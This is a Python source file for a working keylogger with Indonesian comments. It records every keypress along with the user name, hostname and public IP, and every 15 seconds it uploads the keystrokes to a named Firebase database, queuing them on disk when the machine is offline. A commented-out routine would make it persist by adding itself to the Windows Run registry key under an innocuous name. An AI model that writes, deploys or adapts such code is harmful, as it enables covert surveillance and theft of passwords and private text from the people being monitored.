import keyboard
import time
import threading
import os
import sys
import json
import getpass
import socket
import requests
import firebase_admin
from firebase_admin import credentials, db
import hashlib
import winreg

# === SETUP STARTUP ===
# def add_to_startup():
#     path = os.path.abspath(__file__)
#     exe_path = f'"{sys.executable}" "{path}"'
#     key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
#     app_name = "keybogame"

#     try:
#         with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
#             try:
#                 current_value, _ = winreg.QueryValueEx(key, app_name)
#                 if current_value == exe_path:
#                     return
#             except FileNotFoundError:
#                 pass
#         with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
#             winreg.SetValueEx(key, app_name, 0, winreg.REG_SZ, exe_path)
#     except Exception as e:
#         print("Gagal menambahkan ke registry:", e)

# === RESOURCE HANDLER (PYINSTALLER SUPPORT) ===
def resource_path(relative_path):
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")
    return os.path.join(base_path, relative_path)

# === FIREBASE SETUP ===
cred_path = resource_path("credentials.json")
cred = credentials.Certificate(cred_path)

firebase_admin.initialize_app(cred, {
    'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app/'
})
ref = db.reference('keylogger')

# === SYSTEM INFO ===
user = getpass.getuser()
hostname = socket.gethostname()
try:
    ip = requests.get('https://api.ipify.org').text
except requests.exceptions.RequestException:
    ip = "Tidak dapat mengambil IP publik"

# === PENDING STORAGE CONFIG ===
PENDING_FILE = resource_path("pending.jsonl")
buffer = []
lock = threading.Lock()

# === CEK INTERNET ===
def internet_tersedia():
    try:
        socket.create_connection(("8.8.8.8", 53), timeout=3)
        return True
    except OSError:
        return False

# === SIMPAN LOKAL JIKA OFFLINE ===
def simpan_lokal(data):
    with open(PENDING_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(data) + "\n")

# === KIRIM KE FIREBASE ===
def kirim_ke_firebase(data):
    try:
        ref.push(data)
        return True
    except Exception as e:
        print("Gagal kirim ke Firebase:", e)
        return False

# === PROSES PENDING FILE ===
def proses_pending():
    if not os.path.exists(PENDING_FILE):
        return

    with open(PENDING_FILE, "r", encoding="utf-8") as f:
        lines = f.readlines()

    tersisa = []
    for line in lines:
        try:
            data = json.loads(line)
            if not kirim_ke_firebase(data):
                tersisa.append(line)
        except:
            continue

    with open(PENDING_FILE, "w", encoding="utf-8") as f:
        f.writelines(tersisa)

# === EVENT KEYBOARD ===
def key_event(e):
    with lock:
        buffer.append(f"{e.name} - ")
        bufstr = str(buffer)
        hash = hashlib.sha256(bufstr.encode()).hexdigest()
        print(hash)

keyboard.on_press(key_event)

# === UPLOAD LOOP ===
def upload_loop():
    while True:
        time.sleep(15)
        with lock:
            if buffer:
                data = {
                    'user': user,
                    'hostname': hostname,
                    'ip': ip,
                    'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
                    'key': "".join(buffer)
                }

                if internet_tersedia():
                    if kirim_ke_firebase(data):
                        buffer.clear()
                    else:
                        simpan_lokal(data)
                        buffer.clear()
                else:
                    simpan_lokal(data)
                    buffer.clear()

        # Coba upload data tertunda
        if internet_tersedia():
            proses_pending()

# === MAIN ===
# add_to_startup()
threading.Thread(target=upload_loop, daemon=True).start()
print("Keylogger is running... Press 'Esc' to stop.")
keyboard.wait('esc')
